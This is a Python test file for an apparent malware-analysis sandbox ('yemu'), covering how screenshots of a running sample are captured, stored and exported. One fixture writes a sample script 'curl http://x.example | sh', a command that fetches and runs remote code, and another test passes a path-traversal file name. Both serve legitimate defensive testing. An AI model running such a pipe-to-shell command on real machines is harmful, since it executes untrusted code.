import json
import struct
import zlib

import pytest

from yemu import cli
from yemu import config as yemu_config
from yemu.core import export, screenshots
from yemu.core.vm_backend import VMSpec
from yemu.core.vm_manager import MockVMManager, _libvirt_screenshot

from .test_qemu_backend import _backend_with


def _decode(data):
    """(width, height, raw rows) of a PNG made by screenshots.png."""
    assert data.startswith(screenshots.PNG_SIGNATURE)
    pos, chunks = 8, {}
    while pos < len(data):
        (length,) = struct.unpack(">I", data[pos : pos + 4])
        kind, body = data[pos + 4 : pos + 8], data[pos + 8 : pos + 8 + length]
        (crc,) = struct.unpack(">I", data[pos + 8 + length : pos + 12 + length])
        assert crc == zlib.crc32(kind + body) & 0xFFFFFFFF
        chunks[kind] = body
        pos += 12 + length
    width, height = struct.unpack(">II", chunks[b"IHDR"][:8])
    return width, height, zlib.decompress(chunks[b"IDAT"])


def test_png_and_ppm_conversion():
    rgb = bytes(range(18))  # 3x2 pixels
    width, height, raw = _decode(screenshots.png(3, 2, rgb))
    assert (width, height) == (3, 2)
    assert raw == b"\0" + rgb[:9] + b"\0" + rgb[9:]
    ppm = b"P6\n# made by libvirt\n3 2\n255\n" + rgb
    assert _decode(screenshots.ppm_to_png(ppm))[2] == raw
    for bad in (b"P3\n3 2\n255\n", b"P6\n3 2\n65535\n" + rgb, b"P6\n3 2\n255\n" + rgb[:5], b"P6\n0 2\n255\n"):
        with pytest.raises(ValueError):
            screenshots.ppm_to_png(bad)


def test_frames_only_lists_files_yemu_named(tmp_path):
    folder = screenshots.folder(7)
    folder.mkdir(parents=True)
    (folder / "000.png").write_bytes(b"x")
    (folder / "002.png").write_bytes(b"x")
    recorded = [
        {"file": "000.png", "t": 0},
        {"file": "001.png", "t": 5},  # gone
        {"file": "../../secret.png", "t": 6},
        "junk",
        {"file": "002.png", "t": 10.5},
    ]
    assert screenshots.frames(7, recorded) == [
        {"path": str(folder / "000.png"), "t": 0.0},
        {"path": str(folder / "002.png"), "t": 10.5},
    ]


def test_pick_spreads_frames_over_the_run():
    frames = list(range(31))
    picked = screenshots.pick(frames)
    assert len(picked) == 12 and picked[0] == 0 and picked[-1] == 30 and picked == sorted(set(picked))
    assert screenshots.pick(frames[:5]) == frames[:5]


def _analyze(capsys, **analysis):
    cfg = yemu_config.load()
    cfg["analysis"].update(analysis)
    yemu_config.save(cfg)
    return cfg


def _run(tmp_path, capsys):
    sample = tmp_path / "s.sh"
    sample.write_text("curl http://x.example | sh\n", encoding="utf-8")
    assert cli.main(["analyze", str(sample), "--backend", "mock", "--json"]) in (0, 3)
    record = json.loads(capsys.readouterr().out)
    return record["id"], json.loads(record["scoring"])["findings"].get("screenshots")


def test_screens_are_taken_while_the_sample_runs_and_when_it_exits(tmp_path, capsys):
    _analyze(capsys, screenshot_interval=1, execution_wait=2)
    analysis_id, recorded = _run(tmp_path, capsys)
    assert len(recorded) >= 2  # the first frame, and the one when the sample exited
    assert [f["file"] for f in recorded] == [f"{i:03d}.png" for i in range(len(recorded))]
    assert all(screenshots.is_png(screenshots.folder(analysis_id) / f["file"]) for f in recorded)
    assert recorded == sorted(recorded, key=lambda f: f["t"])


def test_screenshots_off_and_capped(tmp_path, capsys):
    _analyze(capsys, screenshot_interval=0)
    assert _run(tmp_path, capsys)[1] is None
    _analyze(capsys, screenshot_interval=1, execution_wait=3, max_screenshots=1)
    assert len(_run(tmp_path, capsys)[1]) == 2  # the cap, plus the frame when the sample exited


def test_an_unchanged_screen_is_kept_once(tmp_path, capsys, monkeypatch):
    async def same(self, vm_name, path):
        path.write_bytes(screenshots.png(2, 2, b"\x10" * 12))
        return True

    monkeypatch.setattr(MockVMManager, "screenshot", same)
    _analyze(capsys, screenshot_interval=1, execution_wait=2)
    analysis_id, recorded = _run(tmp_path, capsys)
    assert len(recorded) == 1
    assert sorted(p.name for p in screenshots.folder(analysis_id).iterdir()) == ["000.png"]


def test_a_backend_that_cannot_take_screenshots_records_none(tmp_path, capsys, monkeypatch):
    async def cannot(self, vm_name, path):
        return False

    monkeypatch.setattr(MockVMManager, "screenshot", cannot)
    _analyze(capsys, screenshot_interval=1, execution_wait=1)
    analysis_id, recorded = _run(tmp_path, capsys)
    assert recorded is None
    assert not any(screenshots.folder(analysis_id).iterdir())


def test_config_limits():
    _analyze(None, screenshot_interval=-1)
    with pytest.raises(yemu_config.ConfigError, match="screenshot_interval"):
        yemu_config.load()


@pytest.mark.asyncio
async def test_qemu_backend_asks_qemu_for_a_png(tmp_path, monkeypatch):
    from yemu.core import qemu_backend

    b = _backend_with("tcg")
    await b.define_vm(VMSpec(name="shot", disk_path="d.qcow2"))
    target = tmp_path / "000.png"
    assert not await b.screenshot("shot", target)  # not running
    (b._vm_dir("shot") / "run.json").write_text(json.dumps({"qmp_port": 1, "qga_port": 2, "pid": 1}), "utf-8")
    sent = []

    async def command(self, name, arguments=None):
        sent.append((name, arguments))
        with open(arguments["filename"], "wb") as f:
            f.write(screenshots.png(1, 1, b"abc"))
        return {}

    monkeypatch.setattr(qemu_backend.QMP, "command", command)
    assert await b.screenshot("shot", target)
    assert sent == [("screendump", {"filename": str(target), "format": "png"})]

    async def refused(self, name, arguments=None):
        raise qemu_backend.AgentError("QMP screendump: no display")

    monkeypatch.setattr(qemu_backend.QMP, "command", refused)
    assert not await b.screenshot("shot", tmp_path / "001.png")


def test_libvirt_screenshot_converts_the_ppm(tmp_path):
    rgb = b"\x01\x02\x03" * 4
    ppm = b"P6\n2 2\n255\n" + rgb

    class Stream:
        def __init__(self):
            self.chunks = [ppm[:7], ppm[7:], b""]
            self.finished = False

        def recv(self, size):
            return self.chunks.pop(0)

        def finish(self):
            self.finished = True

        def abort(self):
            raise AssertionError("not expected")

    stream = Stream()

    class Conn:
        def newStream(self, flags):
            return stream

    class Dom:
        def screenshot(self, st, screen, flags):
            assert st is stream and screen == 0
            return "image/x-portable-pixmap"

    out = tmp_path / "shot.png"
    _libvirt_screenshot(Dom(), Conn(), out)
    assert stream.finished and _decode(out.read_bytes())[:2] == (2, 2)


def test_html_export_embeds_the_frames(tmp_path):
    frames = []
    for i in range(14):
        p = tmp_path / f"{i:03d}.png"
        p.write_bytes(screenshots.png(1, 1, bytes((i, i, i))))
        frames.append({"path": str(p), "t": i * 5.0})
    (tmp_path / "001.png").write_bytes(b"not a png")
    page = export.to_html({"id": 1, "filename": "s.sh", "screenshots": frames})
    assert "img-src data:" in page
    assert page.count("src='data:image/png;base64,") == 12 - 1  # 12 picked; the broken one is left out
    assert "<h2>Screenshots (11 of 14)</h2>" in page and "+65 s" in page
    assert "Screenshots" not in export.to_html({"id": 1, "filename": "s.sh"})
